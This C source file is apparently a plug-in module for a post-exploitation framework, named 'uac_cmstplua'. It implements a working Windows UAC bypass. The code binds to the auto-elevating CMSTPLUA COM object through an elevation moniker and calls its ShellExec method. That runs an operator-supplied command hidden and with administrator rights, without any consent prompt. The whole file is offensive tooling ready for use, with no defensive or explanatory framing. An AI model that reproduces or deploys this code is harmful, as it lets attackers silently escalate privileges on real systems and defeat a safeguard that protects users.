#include "../../module_interface.h"
#include <objbase.h>

// CMSTPLUA COM object auto-elevates without UAC prompt
// CLSID: {3E5FC7F9-9A51-4367-9063-A120244FBEC7}
// Uses ICMLuaUtil interface to call ShellExec with elevation

static const GUID CLSID_CMSTPLUA = {
    0x3E5FC7F9, 0x9A51, 0x4367,
    { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 }
};

static const GUID IID_ICMLuaUtil = {
    0x6EDD6D74, 0xC007, 0x4E75,
    { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C }
};

// ICMLuaUtil vtable layout (partial)
typedef struct ICMLuaUtilVtbl {
    // IUnknown
    HRESULT(STDMETHODCALLTYPE* QueryInterface)(void* This, REFIID riid, void** ppv);
    ULONG  (STDMETHODCALLTYPE* AddRef)(void* This);
    ULONG  (STDMETHODCALLTYPE* Release)(void* This);
    // ICMLuaUtil
    HRESULT(STDMETHODCALLTYPE* Method1)(void* This);
    HRESULT(STDMETHODCALLTYPE* Method2)(void* This);
    HRESULT(STDMETHODCALLTYPE* Method3)(void* This);
    HRESULT(STDMETHODCALLTYPE* Method4)(void* This);
    HRESULT(STDMETHODCALLTYPE* Method5)(void* This);
    HRESULT(STDMETHODCALLTYPE* Method6)(void* This);
    HRESULT(STDMETHODCALLTYPE* Method7)(void* This);
    HRESULT(STDMETHODCALLTYPE* Method8)(void* This);
    HRESULT(STDMETHODCALLTYPE* Method9)(void* This);
    HRESULT(STDMETHODCALLTYPE* Method10)(void* This);
    // ShellExec is method index 10 (0-based from QueryInterface)
    HRESULT(STDMETHODCALLTYPE* ShellExec)(
        void* This,
        LPCWSTR lpFile,
        LPCWSTR lpParameters,
        LPCWSTR lpDirectory,
        ULONG fMask,
        ULONG nShow
    );
} ICMLuaUtilVtbl;

typedef struct {
    ICMLuaUtilVtbl* lpVtbl;
} ICMLuaUtil;

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "uac_cmstplua",
    .description = "UAC bypass via CMSTPLUA COM object auto-elevation"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: <command_to_elevate>";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (FAILED(hr)) {
        const char* err = "CoInitialize failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Moniker-based elevation
    BIND_OPTS3 bo = { 0 };
    bo.cbStruct = sizeof(bo);
    bo.dwClassContext = CLSCTX_LOCAL_SERVER;

    WCHAR moniker[256];
    wsprintfW(moniker, L"Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}");

    ICMLuaUtil* util = NULL;
    hr = CoGetObject(moniker, (BIND_OPTS*)&bo, &IID_ICMLuaUtil, (void**)&util);

    if (FAILED(hr) || !util) {
        CoUninitialize();
        const char* err = "CoGetObject failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Convert args to wide string
    WCHAR cmd[1024];
    MultiByteToWideChar(CP_ACP, 0, (char*)args, args_len, cmd, 1024);
    cmd[min(args_len, 1023)] = L'\0';

    hr = util->lpVtbl->ShellExec(util, cmd, NULL, NULL, 0, SW_HIDE);
    util->lpVtbl->Release(util);
    CoUninitialize();

    if (FAILED(hr)) {
        const char* err = "ShellExec failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    const char* ok = "elevated via CMSTPLUA";
    *output_len = (DWORD)strlen(ok);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, ok, *output_len);
    return MOD_SUCCESS;
}
